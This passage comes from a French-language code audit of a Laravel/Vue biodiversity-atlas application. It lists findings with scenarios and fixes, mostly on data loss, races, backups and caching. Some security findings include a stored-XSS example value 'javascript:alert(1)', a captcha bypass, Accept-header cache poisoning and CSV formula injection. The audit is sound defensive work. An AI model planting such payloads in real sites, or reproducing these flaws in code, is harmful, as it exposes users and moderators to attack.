- **Scénario** : une `commune_ajout` validée par un contributeur disparaît au collect suivant ; une `commune_retrait` validée est réinsérée alors que la contribution reste `validee` (état incohérent).
- **Correction** : fusionner les communes par `(projet_id, code_geographique)` au lieu de tout supprimer/réinsérer ; préserver explicitement les modifications humaines (marqueurs type `note_auto`) ; encapsuler dans une transaction.

### C5. Retrait d'un « nouveau_projet » : les autres contributions du projet sont supprimées en cascade **[vérifié]**
- **Fichiers** : `app/Services/ContributionService.php:493-501`, FK `cascadeOnDelete` (`database/migrations/2026_08_14_100001_create_abc_tables.php:108`).
- **Constat** : `retirerNouveauProjet()` ne détache que la contribution d'origine avant `Projet::delete()` ; la cascade emporte **toutes les autres** contributions et la vérification du projet — malgré le commentaire « le travail humain n'est jamais perdu ».
- **Scénario** : un ABC proposé reçoit ensuite une correction de statut ; un admin retire la proposition initiale → la correction ultérieure et son payload sont détruits. Après une fusion, la contribution migrée vers le canonique peut même provoquer la suppression du projet canonique.
- **Correction** : dans une transaction, détacher/archiver **toutes** les contributions du projet avant suppression (comme le fait `applySignalementInexistant()` ligne ~689) ; refuser le retrait si le projet a été fusionné ou porte d'autres apports humains.

### C6. Retrait d'une contribution : restauration aveugle d'un snapshot qui écrase le plus récent **[vérifié]**
- **Fichiers** : `app/Services/ContributionService.php:381-403`.
- **Constat** : le retrait restaure le snapshot `avant` de la contribution retirée (lu dans l'audit) au lieu de recalculer l'état courant. Sans audit `avant`, le service supprime même la vérification courante (ligne ~393).
- **Scénario** : A passe le projet à `en_cours`, puis B à `termine`. Un modérateur retire A → l'état antérieur à A est restauré et **efface l'effet de B**, qui reste pourtant `validee`.
- **Correction** : rejouer les contributions encore validées dans l'ordre chronologique pour recalculer l'état, ou refuser le retrait lorsqu'une contribution postérieure en dépend.

### C7. Courses de modération : double validation, validation/refus simultanés **[vérifié]**
- **Fichiers** : `app/Services/ContributionService.php:179-236`, `app/Http/Controllers/Admin/ContributionController.php:53-63,79-99`, `app/Services/ContributionAnonymeService.php:250-256`.
- **Constat** : lecture du statut `en_attente` sans verrou ni transaction ; `refuser()` réécrit le statut sans le revérifier ; l'application est une suite d'écritures sans `DB::transaction()`.
- **Scénario** : deux modérateurs traitent le même ID simultanément → projet modifié **et** contribution marquée `refusee`, audits contradictoires ; ou deux validations passent les deux contrôles et appliquent deux fois la même correction.
- **Correction** : `DB::transaction()` + `lockForUpdate()` avec re-contrôle du statut après verrou, ou mise à jour conditionnelle `WHERE statut = 'en_attente'` en vérifiant le nombre de lignes affectées.

### C8. `abc:import-legacy` destructeur, sans garde-fou et non atomique
- **Fichiers** : `app/Console/Commands/ImportLegacyCommand.php:26,42-60,92-110` ; déclencheur automatique `docker/php/entrypoint.sh:53-56`.
- **Constat** : la commande supprime inconditionnellement `audit_log`, `contributions`, `verifications`, `projets`, etc., sans confirmation, `--force` ni vérification que la cible est vide ; les suppressions et les 8 imports ne sont pas dans une transaction ; la réimportation par `updateOrCreate` contourne exclusions et alias.
- **Scénario** : exécutée sur la production, elle efface le travail humain courant et fait réapparaître des projets exclus. Pire : l'entrypoint la déclenche si `projets` est vide alors que des propositions `nouveau_projet` (`projet_id = NULL`) existent → ces contributions sont supprimées. Une erreur en cours d'import (payload JSON invalide ligne ~233) laisse la base vide ou partielle, définitivement commité.
- **Correction** : refuser l'exécution si une table cible contient des données ; confirmation explicite en production ; marqueur « import déjà effectué » ; `DB::transaction()` avec rollback sur tout `Throwable` ; validation préalable du fichier source.

### C9. Le seed réinitialise le mot de passe admin à chaque démarrage du conteneur
- **Fichiers** : `database/seeders/AdminUserSeeder.php:27-40`, appelé par `docker/php/entrypoint.sh:47-49`.
- **Constat** : `updateOrCreate()` réécrit le mot de passe et réattribue le rôle `admin` même lorsque le compte existe déjà.
- **Scénario** : un administrateur change son mot de passe via `/profil` ; au redémarrage du conteneur, `db:seed --force` le remplace par l'ancien `ADMIN_PASSWORD` → l'ancien identifiant redevient valide.
- **Correction** : `firstOrCreate()` (ne créer que si absent) ; jamais modifier mot de passe/rôles d'un compte existant au seed ; commande de réinitialisation séparée et confirmée.

### C10. Sauvegardes : fallback non restaurable, rotation avant copie distante, copie facultative silencieuse
- **Fichiers** : `app/Console/Commands/BackupCommand.php:16-26`, `app/Services/BackupService.php:28-35,90-171`, `app/Services/SqlDumpService.php:17-36,94-113`, `config/abc.php:111-118`.
- **Constat** : (a) sans `pg_dump`, un simple dump `data-only` partiel (pas de schéma, pas de séquences, tables INPN et `doublon_decisions` absentes) est soumis à la **même rotation** que les vrais dumps ; (b) la rotation s'effectue **avant** l'upload distant ; (c) `BACKUP_UPLOAD_CMD` vide renvoie un code 0 → `SUCCESS` sans aucune copie externe, malgré le commentaire « copie distante obligatoire ».
- **Scénario** : sur l'hébergement mutualisé visé par le fallback, 14 exports partiels successifs suppriment les anciens `pg_dump` valides ; après une perte de base, il ne reste que des fichiers incomplets alors que les commandes ont retourné succès. Un échec d'authentification `rclone` est constaté après que la rotation a déjà supprimé la plus ancienne copie.
- **Correction** : faire échouer explicitement le backup si un vrai `pg_dump` n'est pas disponible (ou implémenter un format complet testé) ; ne tourner qu'**après** confirmation de la copie distante ; échouer en production si elle n'est pas configurée.

### C11. Export de déploiement sans réinitialisation des séquences PostgreSQL
- **Fichiers** : `app/Console/Commands/ExportDeployCommand.php:22-29`, `app/Services/SqlDumpService.php:94-113,149-167`.
- **Constat** : le dump réinsère les identifiants explicites des tables à auto-incrément mais ne produit aucun `setval()`.
- **Scénario** : après import dans un schéma neuf, les lignes existantes ont les ID 1→500 mais la séquence `users_id_seq` reste à 1 ; la prochaine inscription ou contribution échoue sur la contrainte d'unicité.
- **Correction** : générer `setval(pg_get_serial_sequence(...))` pour chaque séquence après les insertions ; ajouter un test d'insertion après restauration.

### C12. Géocodage : toute erreur HTTP écrit `lon=0, lat=0` → commune durablement non géocodée **[vérifié partiellement]**
- **Fichiers** : `app/Services/GeocodeService.php:41-43,157-190`, `app/Services/CommuneContourService.php:120-124`, `app/Console/Commands/GeocodeCommand.php:17-23`, `app/Console/Commands/CollectCommand.php:18,39`.
- **Constat** : toute réponse non 2xx qui n'est pas une exception — notamment **429 ou 500** — écrit la sentinelle `0/0`. Le filtre de nouvelle tentative exclut ensuite ces coordonnées, et la commande retourne `SUCCESS`. Pour les contours, `fetched` compte les codes manquants, pas les récupérés.
- **Scénario** : `geo.api.gouv.fr` renvoie 429/500 pour Nancy → Nancy est blacklistée en `0/0`, les collects suivants ne la retentent plus, la carte perd sa géolocalisation.
- **Correction** : ne marquer `0/0` que pour une vraie 404 ; laisser 429/5xx/réseau sans écriture (retry avec backoff) ; compter séparément succès/échecs et retourner `FAILURE` si incomplet.

### C13. Cache de téléchargement indexé par `basename()` : une nouvelle révision de source n'est jamais téléchargée
- **Fichiers** : `app/Services/DownloadService.php:21-29`.
- **Constat** : le cache CSV est indexé par le seul nom de fichier. Or `DataGouvResolver` re-résout l'URL à chaque collect : une nouvelle révision publiée sous le **même nom** (`atlas-biodiversite.csv`) retourne l'ancien fichier en cache, sans aucune requête HTTP, indéfiniment. Deux sources au même nom de fichier peuvent aussi se contaminer.
- **Scénario** : l'OFB publie une nouvelle révision de l'ABC ; le collect continue d'ingérer l'ancienne pendant des mois tandis que `/api/meta` affiche une date de fraîcheur (voir M36).
- **Correction** : clé de cache dérivée de l'URL complète (ou de la source + révision), avec ETag/`last_modified` et politique de rafraîchissement.

### C14. `applyNouveauProjet` ignore les exclusions et les alias : un ABC exclu peut être recréé
- **Fichiers** : `app/Services/ContributionService.php:434-458`, `app/Services/ProjetRepository.php:101-110`.
- **Constat** : la création ne vérifie que l'existence du projet, pas `project_exclusions` ni `project_aliases`. Le repository marque ensuite l'ID comme « ingéré » **avant** de refuser l'upsert, ce qui le protège aussi de `deleteStaleProjects`.
- **Scénario** : un admin exclut un ABC fantaisiste ; une proposition `nouveau_projet` validée le recrée avec le même ID, contourbant l'invariant n°3.
- **Correction** : refuser la création si l'ID est exclu ou aliasé ; ne marquer comme ingéré que les projets réellement acceptés.

### C15. `deleteStaleProjects` : lecture puis suppression en deux temps, sans verrou
- **Fichiers** : `app/Services/CollectService.php:128-155`.
- **Constat** : les candidats sont `pluck()` puis supprimés par un `delete()` séparé. Une contribution ou vérification créée entre les deux (FK en cascade) est détruite avec le projet.
- **Correction** : suppression atomique avec `NOT EXISTS` revérifié dans la même requête, transaction et verrouillage du collect ; test de concurrence.

### C16. Parseur CSV de fallback cassé (apostrophes, champs multilignes)
- **Fichiers** : `app/Services/CsvReaderService.php:111-137,149-188`.
- **Constat** : le fallback découpe les lignes physiques **avant** de gérer les guillemets, et traite une apostrophe n'importe où comme une quote ouvrante. `ABC;L'Arbre;2020` est mal découpé puis ignoré ; les champs multilignes sont cassés. Une seule ligne malformée fait basculer **tout le fichier** dans ce parseur.
- **Scénario** : une source contient des noms avec apostrophes → lignes silencieusement ignorées → projets absents des sources → suppressions « stale » en cascade au collect.
- **Correction** : parseur CSV streaming gérant quotes et multilignes (quote ouvrante uniquement en début de champ) ; bloquer le collect si le taux de lignes ignorées est anormal.

### C17. Import INPN : tables vidées avant validation, sans transaction
- **Fichiers** : `app/Services/InpnImportService.php:38-44,100-101,211-264,616-638`, `app/Console/Commands/InpnImportCommand.php:9-13,23-56,62-90`.
- **Constat** : le « local uniquement » n'est imposé par aucun garde (environnement, confirmation, `--force`) ; chaque source supprime ses données avant insertion, sans transaction ; `registerImport()` enregistre la nouvelle version **avant** la tentative de jointure spatiale ; le SQL GPKG ne gère que les colonnes ENP malgré l'APA annoncée.
- **Scénario** : commande lancée par erreur en production, ou fichier secondaire absent après validation du premier → référentiel ZNIEFF/Natura/aires vide ou partiel, interface publique annonçant une base « à jour », export SQL propageant des jointures vides.
- **Correction** : verrouiller la commande hors environnement autorisé ; prévalider tous les fichiers et schémas ; import en tables staging dans une transaction avec bascule atomique ; enregistrer la version après succès de la jointure.

---

## Moyennes

### M1. Captcha « maison » contournable trivialement **[vérifié]**
- **Fichiers** : `app/Services/ContributionAnonymeService.php:88-117`, `app/Http/Controllers/Api/ContributionAnonymeController.php:34-37`.
- **Constat** : le défi `challenge()` retourne `a` et `b` **en clair** dans le JSON. Un robot appelle le endpoint, lit les deux chiffres, calcule la somme et soumet — la signature HMAC n'empêche que la falsification du défi, pas sa résolution.
- **Correction** : ne pas renvoyer les opérandes (défi stocké côté serveur ou question dont la réponse n'est pas déductible de la réponse HTTP) ; s'appuyer sur le plafond IP et le honeypot comme défenses principales, documentées comme telles.

### M2. Erreur SMTP après commit : 500 au visiteur alors que la proposition est enregistrée **[vérifié]**
- **Fichiers** : `app/Http/Controllers/Api/ContributionAnonymeController.php:163-172`, `app/Services/ContributionAnonymeService.php:180-224`.
- **Constat** : `proposer()` commit sa transaction, puis `notifierModerateurs()` envoie les emails **synchrones** sans `try/catch`.
- **Scénario** : SMTP indisponible → le visiteur reçoit une 500 alors que sa proposition et son jeton existent ; il réessaie → doublons ; les modérateurs suivants de la boucle ne sont jamais notifiés.
- **Correction** : file/outbox après commit (un job par destinataire) ; à défaut, intercepter l'erreur mail et retourner quand même le 201 avec référence + lien de suivi.

### M3. Notes internes exposées publiquement **[vérifié partiellement]**
- **Fichiers** : `app/Http/Controllers/ContributionHistoriqueController.php:161-163` (`note_admin` rendue pour toute contribution `refusee`, y compris dans la liste publique), `resources/js/Pages/Verify.vue:476-477` (`p.note_auto` rendue sans contrôle de rôle alors que `Verification.php` la désigne « jamais affichée publiquement »).
- **Correction** : ne pas envoyer `note_admin`/`note_auto` dans les props publiques ; les réserver aux vues admin/modérateur.

### M4. Double initialisation et double comptage Matomo en navigation SPA
- **Fichiers** : `resources/js/Components/ConsentBanner.vue:6,37-68`, `resources/js/app.js:12-18`.
- **Constat** : `matomoLoaded` est local à chaque instance du bandeau alors que le script et `window._paq` sont globaux ; chaque navigation Inertia recrée le composant et réinsère `matomo.js`, tandis que le handler `router.on('navigate')` envoie un autre `trackPageView`.
- **Correction** : singleton d'initialisation (drapeau global / ID de script) ; un seul responsable des pageviews (initial + SPA).

### M5. URLs `javascript:` stockées puis rendues cliquables **[vérifié côté serveur]**
- **Fichiers** : `resources/js/map/popupBuilders.js:80` (echapement des guillemets seulement), `resources/js/Pages/Projet.vue:215`, `resources/js/Pages/Verify.vue:511`, `resources/js/Pages/Admin/Contributions.vue:335,348` ; côté serveur `lien` validé comme simple `string` (`app/Http/Controllers/Api/VerificationController.php:33`, `ContributionController.php`, canal anonyme : `sourceValide` existe mais `lien` n'y passe pas).
- **Scénario** : un contributeur publie `lien=javascript:alert(1)` ; la valeur arrive dans les fiches, la worklist, les popups et le panneau de modération ; un clic sur « Lien source » exécute le code — ciblage possible des modérateurs qui consultent précisément les sources.
- **Correction** : n'accepter que `http:`/`https:` côté serveur **et** client (`new URL()`) ; afficher en texte non cliquable toute autre valeur ; tester `javascript:`, `data:`, `vbscript:`.

### M6. Le client détruit le DOM SSR au lieu de l'hydrater **[vérifié]**
- **Fichiers** : `resources/js/app.js:6,51-54` (`createApp(...).mount(el)`) à comparer avec `resources/js/ssr.js:18-24` (`createSSRApp`).
- **Constat** : en production SSR, le HTML serveur est vidé puis remplacé par un rendu client complet — perte du bénéfice SSR (SEO, perception de rapidité) et FOUC possible.
- **Correction** : utiliser `createSSRApp` dans le bundle client ; vérifier l'hydratation de toutes les pages en production.

### M7. Branche mobile/desktop différente entre SSR et client
- **Fichiers** : `resources/js/Pages/Projet.vue:105` (deux branches `<ProjetMap v-if="...isDesktop">`).
- **Constat** : `isDesktop` vaut toujours `true` pendant le SSR mais utilise `matchMedia()` côté client → arbres différents, mismatch d'hydratation sur mobile (aggravé par M6 une fois corrigé).
- **Correction** : une seule carte pilotée par CSS, ou choix responsive retardé à `onMounted` avec premier rendu identique.

### M8. Faux succès dans l'admin Actualités
- **Fichiers** : `resources/js/Pages/Admin/Actualites.vue:135-141,155-156`.
- **Constat** : `await router.post/put/delete` puis affichage immédiat d'un succès. Dans Inertia, `router.visit()` ne retourne pas la promesse HTTP et une validation 422 passe par `onError`, pas par une rejection attrapable.
- **Scénario** : titre de plus de 255 caractères → le serveur refuse (max:255) mais l'UI affiche « Actualité enregistrée » et efface la saisie.
- **Correction** : `useForm` ou callbacks `onSuccess`/`onError` ; n'afficher le succès et réinitialiser que dans `onSuccess`.

### M9. Mini-carte projet jamais reconstruite après un reload Inertia
- **Fichiers** : `resources/js/Components/ProjetMap.vue:95-135`, déclenché par `resources/js/Pages/Projet.vue:57`.
- **Constat** : marqueurs/contours créés uniquement dans `onMounted`, aucun `watch` sur `props.projet`. Si le projet n'avait aucun point géocodé, sortie précoce ligne 96 → la carte n'est **jamais** initialisée, même après ajout de la première commune.
- **Correction** : surveiller `geoPoints`/`projet.id`/`projet.statut`, détruire-reconstruire les layers, initialiser la carte si nécessaire ; annuler les requêtes de contours obsolètes.

### M10. Double soumission des verdicts sur /verify → audit dupliqué **[vérifié côté backend]**
- **Fichiers** : `resources/js/Pages/Verify.vue:334-352,814-815` (pas de garde `sending`, bouton non désactivé) ; `app/Http/Controllers/Api/VerificationController.php` (`updateOrCreate` + `AuditLog::create` inconditionnel).
- **Scénario** : double-clic sur « Enregistrer le verdict » → deux `POST /api/verifications` → deux entrées d'audit et course sur la valeur finale.
- **Correction** : garde `if (saving) return` + bouton désactivé ; côté serveur, transition conditionnelle et audit lié à la ligne effectivement modifiée.

### M11. Formulaires de verdict figés sur d'anciennes props
- **Fichiers** : `resources/js/Pages/Verify.vue:71,123` (reloads aux lignes 89, 173, 212, 250).
- **Constat** : `forms[p.id]` est créé une fois puis jamais resynchronisé avec `props.projets` après un `router.reload()`.
- **Scénario** : ouvrir/fermer un verdict (initialise le cache), appliquer une correction via le modal qui recharge `projets`, rouvrir le verdict → les anciennes valeurs réapparaissent et peuvent écraser la correction rechargée.
- **Correction** : recréer le formulaire depuis le `p` courant à chaque `ouvrirVerdict`, ou invalider le cache après chaque reload.

### M12. Courses asynchrones après destruction des cartes Leaflet
- **Fichiers** : `resources/js/Components/ProjetMap.vue:95-142`, `resources/js/Components/MapExplorer.vue:543-570,595-599`.
- **Constat** : imports dynamiques et requêtes non annulés, pas de drapeau `destroyed` ; `ProjetMap` met `map = null` au unmount alors que ses continuations utilisent encore `map`/`mapRef`.
- **Scénario** : quitter la fiche pendant le chargement des contours (jusqu'à 60 s) → `.addTo(map)` avec `map === null`, `fitBounds()` plante.
- **Correction** : `AbortController` + drapeau `destroyed` vérifié après chaque `await` ; annuler debounce/timers/`requestAnimationFrame` au unmount.

### M13. `history.replaceState(null)` casse le retour arrière Inertia de la FAQ
- **Fichiers** : `resources/js/Pages/Faq.vue:158-161`.
- **Constat** : `replaceState(null, ...)` efface `history.state.page` et les informations de scroll gérées par Inertia.
- **Correction** : `history.replaceState(history.state, '', '#…')` ou `router.replace()` avec `preserveState`/`preserveScroll`.

### M14. Lien « Refuser » d'un email silencieusement inefficace hors première page
- **Fichiers** : `resources/js/Pages/Admin/Contributions.vue:128-132`.
- **Constat** : le watch ne recherche `mailCid` que dans `cards` (les 20 contributions de la page courante) ; si absent, rien ne se passe et aucune erreur n'est affichée.
- **Scénario** : plus de 20 propositions en attente ; le modérateur clique « Refuser » dans le mail pour une proposition en page 2+ → atterrissage page 1 sans ouverture du formulaire.
- **Correction** : charger la contribution par son ID (ou rediriger vers sa page) ; afficher une erreur explicite si introuvable/déjà traitée.

### M15. Debounces non annulés : réponses obsolètes et navigation après unmount
- **Fichiers** : `resources/js/Components/SuggestionModal.vue:151-163`, `resources/js/Pages/ProposerAbc.vue:41-53`, `resources/js/Pages/Admin/Comptes.vue:26-35`, `resources/js/Pages/PatrimoineNaturaListe.vue:35-46`, `resources/js/Pages/PatrimoineZnieffListe.vue:31-42`.
- **Scénario** : recherche « Paris » puis « Lyon » ; si la réponse Paris arrive en dernier, elle écrase les résultats Lyon. Ou : quitter la page dans les 300 ms → le timer exécute un `router.get()` et ramène l'utilisateur sur la page quittée.
- **Correction** : `clearTimeout` dans `onBeforeUnmount`, `AbortController` + numéro de séquence ; n'appliquer une réponse que si elle correspond à la requête courante.

### M16. « Recentrer » exclut les points ultramarins
- **Fichiers** : `resources/js/Components/MapExplorer.vue:428-440`.
- **Constat** : dès que l'étendue dépasse 20° de longitude ou 15° de latitude, `fitView()` cadre sur `METRO` au lieu des points filtrés.
- **Correction** : `map.fitBounds(pts)` pour tous les points, ou action séparée explicitement nommée « Vue Métropole ».

### M17. Les anciens assets ne sont pas restaurés si un build échoue
- **Fichiers** : `package.json:6` (script de build).
- **Constat** : la restauration `--restore` est le dernier maillon d'une chaîne `&&` ; si `vite build` ou `vite build --ssr` échoue après avoir vidé les répertoires de sortie, elle n'est jamais exécutée.
- **Correction** : garantir `--restore` dans un `finally`/`trap`, ou builder dans un répertoire de staging puis basculer atomiquement après succès des deux builds.

### M18. Dates « jour seul » décalées d'un jour hors fuseaux positifs
- **Fichiers** : `resources/js/Components/MapExplorer.vue:519`, `resources/js/Pages/Actualites.vue:14-15`, `resources/js/Pages/Actualite.vue:17-18`.
- **Constat** : `new Date('YYYY-MM-DD')` est interprété comme minuit **UTC**, puis formaté dans le fuseau local.
- **Scénario** : à la Guadeloupe, la source `2026-07-09` et une actualité du 9 juillet sont affichées au 8 juillet ; le SSR Node (UTC) et le client local peuvent afficher deux dates différentes.
- **Correction** : formater avec `timeZone: 'UTC'`, ou analyser année/mois/jour sans conversion (parseur à midi local déjà présent dans `Pages/Map.vue`).

### M19. Publication de contribution non atomique
- **Fichiers** : `app/Http/Controllers/PropositionAbcController.php:133-153`, `app/Services/ContributionService.php:444-470`, `app/Http/Controllers/Api/ContributionController.php:161-187`.
- **Constat** : les contrôleurs ne nettoient que lorsque le service retourne `ok=false`, pas lorsqu'une exception est levée ; la création du projet, le géocodage et l'écriture de vérification ne sont pas dans une transaction.
- **Scénario** : `Projet::create()` réussit puis le géocodage échoue → projet orphan **public** et contribution restée `en_attente`.
- **Correction** : précharger les appels HTTP avant les écritures ; transaction création + application + audit ; `catch (Throwable)` avec rollback et réponse contrôlée ; invalidation des caches après commit.

### M20. Anonymat / suppression de compte n'invalident pas le cache API V1
- **Fichiers** : `app/Http/Controllers/Auth/ProfilController.php:49-55,80-101`, `app/Providers/AppServiceProvider.php:95-96`, `app/Http/Middleware/CacheApiResponse.php:38-47`, `config/api.php:30`.
- **Scénario** : une fiche V1 contenant le nom du contributeur est mise en cache ; l'utilisateur active l'anonymat (ou supprime son compte) → l'ancien nom continue d'être servi jusqu'à 3600 s (problème RGPD).
- **Correction** : observateur `User` → `ApiCache::invalidate()` après commit ; test via les vraies routes sans invalidation manuelle.

### M21. Validations obligatoires par type absentes sur le canal inscrit **[vérifié partiellement]**
- **Fichiers** : `app/Http/Controllers/Api/ContributionController.php:39-47,159-183`, `app/Services/ContributionService.php:80-97,214-225`.
- **Constat** : contrairement au canal anonyme, une date, un statut, un lien, une note ou un texte peut être **vide** ; `annee_fin < annee_debut` est accepté.
- **Scénario** : sur une fiche « Dates confirmées : 2020–2022 », un membre poste `type=date_debut` avec seulement `source` → passage à `confirme_date`, suppression de l'ancienne ligne, aucune nouvelle ligne, contribution marquée `validee`.
- **Correction** : règles `required_if:type,…` par type ; exiger `annee_debut_suggeree` pour `date_debut`, `statut_suggere` pour `statut`, URL HTTP(S) pour `lien`, contenu non blanc pour `note`/`autre` ; contrôler `annee_fin >= annee_debut` dans le service avant toute écriture.

### M22. `accepte_licence=false` enregistré puis ignoré
- **Fichiers** : `app/Http/Controllers/Api/ContributionController.php:24-25,58,161-183`, `app/Http/Controllers/ContributionHistoriqueController.php:161-163`.
- **Scénario** : un client appelle l'API avec `accepte_licence=false` → 201, contribution appliquée, puis `GET /api/contributions` et l'historique public exposent son `payload_json` et son commentaire, contredisant la base légale documentée (`licence_acceptee`).
- **Correction** : refuser explicitement `false` à la création ; filtrer toutes les lectures publiques et exports sur `licence_acceptee != false`.

### M23. Validations plus larges que les colonnes PostgreSQL (varchar 255) → erreur 500 **[vérifié]**
- **Fichiers** : `database/migrations/2026_08_14_100001_create_abc_tables.php:15,87,99` (`projets.structure_porteuse`, `verifications.lien`, `contributions.commentaire` en `string()` = varchar(255)) ; validations à 300/500/1000/2000 dans `ContributionController.php:42-47`, `ContributionAnonymeController.php:75`, `PropositionAbcController.php:37,45-46`. Aucune migration ultérieure n'élargit ces colonnes.
- **Scénario** : un commentaire de 300 caractères passe la validation mais l'INSERT PostgreSQL échoue (500) ; les tests SQLite (`:memory:`) ne détectent pas la limite.
- **Correction** : migrer les contenus longs en `text` ou `string(n)` adapté ; aligner les règles de validation ; tests d'intégration PostgreSQL aux limites.

### M24. Code INSEE bien formé mais inexistant accepté → commune fictive publiée
- **Fichiers** : `app/Http/Controllers/PropositionAbcController.php:43,97-100`, `app/Http/Controllers/Api/ContributionController.php:51,133-138`, `app/Services/ContributionService.php:962-994`.
- **Scénario** : `00000` satisfait la regex ; l'API géographique répond 404, `$detail === null`, le contrôle d'anomalie fait `continue`, puis `createCommunes()` insère quand même une commune fictive (nom fourni, coordonnées nulles). Une indisponibilité amont (réponse non successful) a le même effet.
- **Correction** : refuser les codes absents du référentiel ; ne jamais publier sur un `null` ; distinguer 404 / erreur réseau / 5xx et avorter sans écriture en cas d'indisponibilité.

### M25. Poisoning de variante de cache API V1 via l'en-tête `Accept`
- **Fichiers** : `app/Http/Middleware/CacheApiResponse.php:38-47`, `app/Support/ApiCache.php:33-39`, `app/Http/Controllers/Api/V1/Controller.php:14-22`.
- **Constat** : la représentation dépend de `Accept: application/geo+json` mais la clé de cache ne contient que méthode + chemin + query string, et aucun `Vary: Accept` n'est posé.
- **Scénario** : un premier GET avec `Accept: application/geo+json` met du GeoJSON en cache ; un second GET de la même URL avec `Accept: application/json` reçoit cette entrée GeoJSON pendant tout le TTL (et inversement).
- **Correction** : intégrer la représentation normalisée (`json`/`geojson`) dans `ApiCache::key()` + poser `Vary: Accept` ; tests dans les deux ordres.

### M26. ETag du GeoJSON ignorant les vérifications et contributions
- **Fichiers** : `app/Http/Controllers/Api/GeoJsonController.php:30-49`, `app/Services/GeoJsonService.php:19-25,37-48,70-73`.
- **Constat** : l'ETag ne couvre que `projets`, `communes` et `users`, alors que le GeoJSON sérialise aussi `verifications` (etat/note/lien) et des données de contributions.
- **Scénario** : un modérateur change uniquement `verifications.etat` → ETag inchangé → les clients avec `If-None-Match` reçoivent un 304 et conservent indéfiniment l'ancien statut/note.
- **Correction** : inclure toutes les tables sources dans l'ETag (ou un epoch de version / hash du contenu réellement sérialisé).

### M27. Sitemap : invalidation sur la mauvaise clé + non invalidé après un collect **[vérifié partiellement]**
- **Fichiers** : `app/Http/Controllers/Admin/ActualiteController.php:92-95` (oublie `abc:sitemap` alors que la clé active est `abc:sitemap:v2`, `app/Services/SitemapService.php:27-33`) ; `app/Services/CollectService.php:72-75` (le collect n'invalide que `ApiCache`).
- **Scénario** : publication/masquage d'une actualité → le XML v2 reste servi avec les anciennes URL jusqu'à 12 h ; après un collect, créations/suppressions/renommages absents ou présents à tort dans le sitemap (cache 12 h applicatif + 1 h HTTP).
- **Correction** : oublier `SitemapService::CACHE_KEY` et les clés héritées (ou invalidation commune) ; invalider/regénérer le sitemap sur les écritures concernées ; indexer sa clé sur le même epoch que les données.

### M28. Slugs d'actualités ni uniques ni garantis non vides
- **Fichiers** : `app/Http/Controllers/Admin/ActualiteController.php:42-44,65-67`, colonne `UNIQUE` (migration `2026_08_14_100001:128`).
- **Scénario** : deux actualités au même titre → contrainte SQL et 500 ; renommage en titre existant → idem ; titre composé uniquement d'emoji → `slug=''` et article inaccessible.
- **Correction** : suffixe `-2`, `-3`… avec nouvelle tentative sur contrainte unique (en excluant l'ID courant en update) ; slug de secours non vide.

### M29. Alias de projets ignorés dans l'unicité des slugs → détournement d'URL
- **Fichiers** : `app/Models/Projet.php:55-65` (`makeUniqueSlug()` ne consulte que `projets`), `app/Http/Controllers/Admin/ProjetController.php:104-116`, `app/Http/Controllers/PageController.php:64-68`.
- **Scénario** : `foo` est l'alias historique du projet A ; un admin renomme B en « Foo » → B reçoit aussi le slug `foo` ; `/abc/foo` affiche B au lieu de rediriger vers A.
- **Correction** : inclure `project_aliases.alias_slug` dans le calcul de disponibilité ; gérer les collisions entre les deux tables dans une transaction.

### M30. `abc:import-sql` peut casser sa propre transaction et mentir sur le rollback
- **Fichiers** : `app/Console/Commands/ImportSqlCommand.php:69-85,98-110`.
- **Constat** : seuls `BEGIN`, `COMMIT`, `START TRANSACTION`, `END` sous forme exacte sont ignorés ; `ROLLBACK`, `COMMIT WORK`… sont exécutés **dans** la transaction Laravel et peuvent la terminer prématurément.
- **Scénario** : un fichier contient `BEGIN; DELETE…; ROLLBACK; INSERT…; COMMIT;` → le `ROLLBACK` brut termine la transaction PDO, l'`INSERT` suivant est autocommitté, la finalisation échoue : la commande retourne un échec **tout en laissant l'insertion persistée**, alors que le catch affirme « rien n'a été écrit ».
- **Correction** : refuser tout ordre de contrôle de transaction non supporté avant exécution (liste blanche de relevés).

### M31. Échecs des tâches planifiées en arrière-plan silencieux
- **Fichiers** : `routes/console.php:16-19,28-36,41-44`.
- **Constat** : `runInBackground()` sans `sendOutputTo()`, `onFailure()` ni listener ; Laravel redirige la sortie vers `/dev/null` et n'élève pas d'exception sur le code de sortie final.
- **Scénario** : l'upload de backup échoue à 04:00 → message perdu, aucune alerte, et la rotation a déjà pu supprimer des copies (cf. C10).
- **Correction** : journaliser chaque sortie dans un fichier persistant ; alerter via `onFailure()` ou un listener `ScheduledBackgroundTaskFinished` contrôlant `exitCode`.

### M32. Watchdog SSR : succès sans vérification, pas de garde de chevauchement, ignore `INERTIA_SSR_ENABLED=false` **[vérifié partiellement]**
- **Fichiers** : `app/Console/Commands/SsrWatchdogCommand.php:19-23,82-111,158-173`, `routes/console.php:23`, `config/inertia.php:24-30`.
- **Constat** : le code de retour d'`exec()` n'est pas capturé, le PID n'est pas validé, aucun health-check après lancement → `SUCCESS` inconditionnel ; `startProcess()` ne vérifie pas que le port est libre (hors chemin `--restart`) ; le scheduler `everyMinute()` n'a ni `withoutOverlapping` ni `onOneServer` et ne consulte jamais `inertia.ssr.enabled`.
- **Scénario** : `SSR_NODE_BIN` inexistant ou port occupé → « processus lancé », code 0, SSR toujours down ; SSR désactivé volontairement → le watchdog le relance chaque minute.
- **Correction** : contrôler code d'exécution, PID et `/health` dans un délai borné ; `FAILURE` sinon ; conditionner le scheduler à `inertia.ssr.enabled` ; ajouter `withoutOverlapping()`.

### M33. Migration de réparation des slugs incomplète
- **Fichiers** : `database/migrations/2026_08_18_000001_ensure_projets_slug.php:16-19,32-39,57-64`.
- **Constat** : si la colonne `slug` existe déjà, la migration ne recrée aucun index unique ; son backfill ne traite que `NULL`, pas les chaînes vides, malgré le contrat écrit dans le commentaire.
- **Correction** : détecter et recréer l'index, dédupliquer puis rétro-remplir `NULL` **et** `''` avant de poser la contrainte unique ; tests de migration sur ces cas.

### M34. `abc:data-fix` choisit une homonyme selon sa population
- **Fichiers** : `app/Console/Commands/DataFixCommand.php:434-456` (écriture automatique :214-229).
- **Constat** : en cas d'homonymes exactes, le code conserve la commune la plus peuplée — critère sans valeur probante.
- **Scénario** : « Saint-Jean » / « Saint-Martin » → la plus peuplée est attachée au projet Fonds vert, potentiellement dans le mauvais département.
- **Correction** : n'accepter qu'une correspondance exacte unique, ou exiger un département/EPCI concordant ; sinon mise en vérification manuelle.

### M35. Exports CSV sans échappement + injection de formules tableur
- **Fichiers** : `app/Services/ExportService.php:56-71`, `app/Console/Commands/VerifyCommand.php:78-105`, `app/Console/Commands/ExportCommand.php:17-26`.
